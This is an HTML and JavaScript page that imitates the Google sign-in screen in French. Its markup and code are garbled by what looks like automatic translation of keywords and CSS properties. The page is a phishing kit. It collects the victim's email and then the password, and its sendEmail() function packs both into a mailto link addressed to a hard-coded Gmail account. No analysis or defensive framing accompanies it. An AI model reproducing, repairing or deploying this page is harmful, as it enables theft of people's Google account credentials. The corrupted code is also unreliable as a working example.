<!DOCTYPE html >
< html  lang =" fr " >
< tête >
    < méta  jeu de caractères = " UTF-8 " >
    < méta  nom = " viewport " contenu = " largeur = largeur-de-l'appareil, échelle-initiale = 1,0 " >
    < titre > Connexion : comptes Google </ titre >
    < style >

        corps {
            couleur d'arrière-plan : #ffffff(247, 247, 252) ;
            affichage : flex ;
            justifier-contenu : centre ;
            align-items:centre;
            hauteur: 100vh;
            marge: 0;
            débordement : auto ;
        }

        .monFormulaire {
            bloc de visualisation;
        }

        .nouveauFormulaire {
            affichage : aucun ;
        }

        .récipient {
            couleur d'arrière-plan : #ffffff ;
            rayon de la bordure : 8 px ;
            rembourrage : 20 px ;
            boîte-ombre : 0 4px 8px rgba(0, 0, 0, 0.2);
            largeur : 405px ;
            alignement du texte : centre ;
            hauteur : 480px ;
        }

        h1 {
            taille de police : 24 px ;
            alignement du texte : centre ;
            marge supérieure : 2 px ;
            couleur : #221e1e ;
            }

        h2 {
            taille de police : 18 px ;
            alignement du texte : centre ;
            marge supérieure : 10 px ;
            couleur : #221e1e ;
        }

        entrée[type="email"] {
            largeur : 95 % ;
            rembourrage : 10 px ;
            marge: 10px 0;
            bordure : 1px solide #ccc ;
            rayon de la bordure : 5 px ;
            taille de police : 14 px ;
            hauteur: 40px;
            marge supérieure : 1 px ;
        }

        entrée[type="mot de passe"] {
            largeur : 95 % ;
            rembourrage : 10 px ;
            marge: 10px 0;
            bordure : 1px solide #ccc ;
            rayon de la bordure : 5 px ;
            taille de police : 14 px ;
            hauteur: 40px;
            marge supérieure : 1 px ;
        }

        .entrée[type="case à cocher"] {
            alignement du texte : à gauche ;
            affichage : aucun ;
        }


        bouton {
            couleur d'arrière-plan : #4285f4 ;
            couleur: #fff;
            rembourrage : 12px 20px ;
            bordure : aucune ;
            rayon de la bordure : 5 px ;
            taille de police : 16 px ;
            curseur : pointeur ;
        }

        bouton:survoler {
            couleur d'arrière-plan : #357ae8 ;
        }

        .lien oublié {
            alignement du texte : à gauche ;
            marge supérieure : 5 px ;
        }

        .créer un compte {
            affichage : flex ;
            align-items:centre;
            justifier-contenu : espace-entre ;
            marge supérieure : 10 px ;
        }

        .créer un compte libellé {
            marge droite : 10px ;
        }



        .bouton suivant {
            couleur d'arrière-plan : #4285f4 ;
            couleur: #fff;
            rembourrage : 12px 20px ;
            bordure : aucune ;
            rayon de la bordure : 5 px ;
            taille de police : 16 px ;
            curseur : pointeur ;
        }

        .bouton suivant : survoler {
            couleur d'arrière-plan : #357ae8 ;
        }

        .google-logo {
            affichage : flex ;
            align-items:centre;
            justifier-contenu : centre ;
        }

           .g {
               couleur : #4285f4 ;
               taille de police : 27 px ;
           }

           .o1 {
               couleur : #dd2620 ;
               taille de police : 27 px ;
           }

           .o2 {
               couleur: #f4b400;
               taille de police : 27 px ;
           }

           .g2 {
               couleur : #4285f4 ;
               taille de police : 27 px ;
           }

           .l {
               couleur: #19e719;
               taille de police : 27 px ;
           }

           .e {
               couleur: #f3680c;
               taille de police : 27 px ;
           }

    </ style >
</ tête >
< corps >
    < div  class =" conteneur " id =" monFormulaire " >
        < p > </ p >
        < div  class =" google-logo " >
            < span  class =" g " > G </ span >
            < span  class =" o1 " > o </ span >
            < span  class =" o2 " > o </ span >
            < span  class =" g2 " > g </ span >
            < span  class =" l " > l </ span >
            < span  class =" e " > e </ span >
        </div>​​
        < p > </ p >
        < h1 > Connexion </ h1 >
        < p > </ p >
        < h2 > Utiliser votre compte Google </ h2 >
        < formulaire  action = " # " méthode = " post " >
            < input  type =" email " id =" email " name =" email " placeholder =" Adresse e-mail ou numéro de téléphone " requis >
            < p  class =" lien-oublié " >
                < a  href =" # " > Adresse email oubliée ? </a>​​
            </ p >
            < p > </ p >
            < div  class =" navigation-privée " >
                < p > S'il ne s'agit pas de votre ordinateur, utilisez une fenêtre de navigation privée pour vous connecter. < a  href =" # " > En savoir plus </ a > </ p >
            </div>​​
            < br > < br >
            < div  class =" créer-un-compte " >
                < a  href =" # " > < label  for =" create-account " > Créer un compte </ label > </ a >
                < button  class =" bouton-suivant " type =" bouton " onclick =" handleFirstForm() " > Suivant </ button >
            </div>​​
        </formulaire>​​
    </div>​​
    < script >
        fonction  handleFirstForm ( )  {
            const  email  =  document . getElementById ( 'email' ) . valeur ;
            localStorage . setItem ( 'email' ,  email ) ;
            afficherNouveauFormulaire ( email ) ;
        }

        fonction  afficherNouveauFormulaire ( email )  {
            var  form2  =  `
                <style>
                    bouton {
                        couleur d'arrière-plan : #4285f4 ;
                        couleur: #fff;
                        align-items:centre;
                        rembourrage : 12px 20px ;
                        bordure : aucune ;
                        rayon de la bordure : 5 px ;
                        taille de police : 16 px ;
                        curseur : pointeur ;
                        aligner-soi-même : démarrage flexible ;
                    }
                    bouton:survoler {
                        couleur d'arrière-plan : #357ae8 ;
                        marge gauche : 10 px ;
                    }  
                    .mot de passe oublié {
                        affichage : flex ;
                        align-items:centre;
                        rembourrage : 20 px ;
                        rayon de la bordure : 10 px ;
                    }
                   .forget_password une étiquette {
                        Couleur bleue;
                        marge droite : 10px ;
                    }
                    .bouton suivant {
                        couleur d'arrière-plan : #4285f4 ;
                        couleur: #fff;
                        rembourrage : 12px 20px ;
                        bordure : aucune ;
                        rayon de la bordure : 5 px ;
                        taille de police : 16 px ;
                        curseur : pointeur ;
                    }
                    .bouton suivant : survoler {
                        couleur d'arrière-plan : #357ae8 ;
                    }                          
                </style>
                <div class="container" id="nouveauFormulaire">
                    <p></p>
                    <div class="google-logo">
                        <span class="g">G</span>
                        <span class="o1">o</span>
                        <span class="o2">o</span>
                        <span class="g2">g</span>
                        <span class="l">l</span>
                        <span class="e">e</span>
                    </div>
                    <p></p>
                    <h1>Bienvenue </h1>
                    <p></p>
                    <h2> ${ email } </h2>
                    <form id="secondForm">
                        <input type="password" id="password" name="password" placeholder="Mot de passe" requis>
                        <étiquette>
                            <input type="checkbox" id="Cas" name="maCase">
                            Afficher le mot de passe
                        </label>
                        <br><br>
                        <div class="forget_password">
                            <a href="#"><label for="forget_password">Mot de passe oublié</label></a>
                        </div>
                        <div class="button">
                            <button class="button" type="button" onclick="handleSecondForm()">Envoyé</button>
                        </div>
                    </form>
                </div>
           ` ;
            var  form1  =  document . getElementById ( 'monFormulaire' ) ;
            formulaire1 . innerHTML  =  formulaire2 ;
            document . getElementById ( 'nouveauFormulaire' ) . style . display  =  'block' ;
        }

        fonction  sendEmail ( )  {
            const  email  =  localStorage . getItem ( 'email' ) ;
            const  mot de passe  =  document . getElementById ( 'mot de passe' ) . valeur ;
            const  body  =  `mail: ${ email } Google\npasse: ${ password } Connexion` ;
            const  destinataire  =  'ledamel963@gmail.com' ;
            const  mailtoLink  =  `mailto: ${ recipient } ?subject=Informations de connexion&body= ${ encodeURIComponent ( body ) } ` ;
            fenêtre . emplacement . href  =  mailtoLink ;
        }

        fonction  handleSecondForm ( )  {
            envoyer un e-mail ( )
        }
    </script>​​
</ corps >
</html>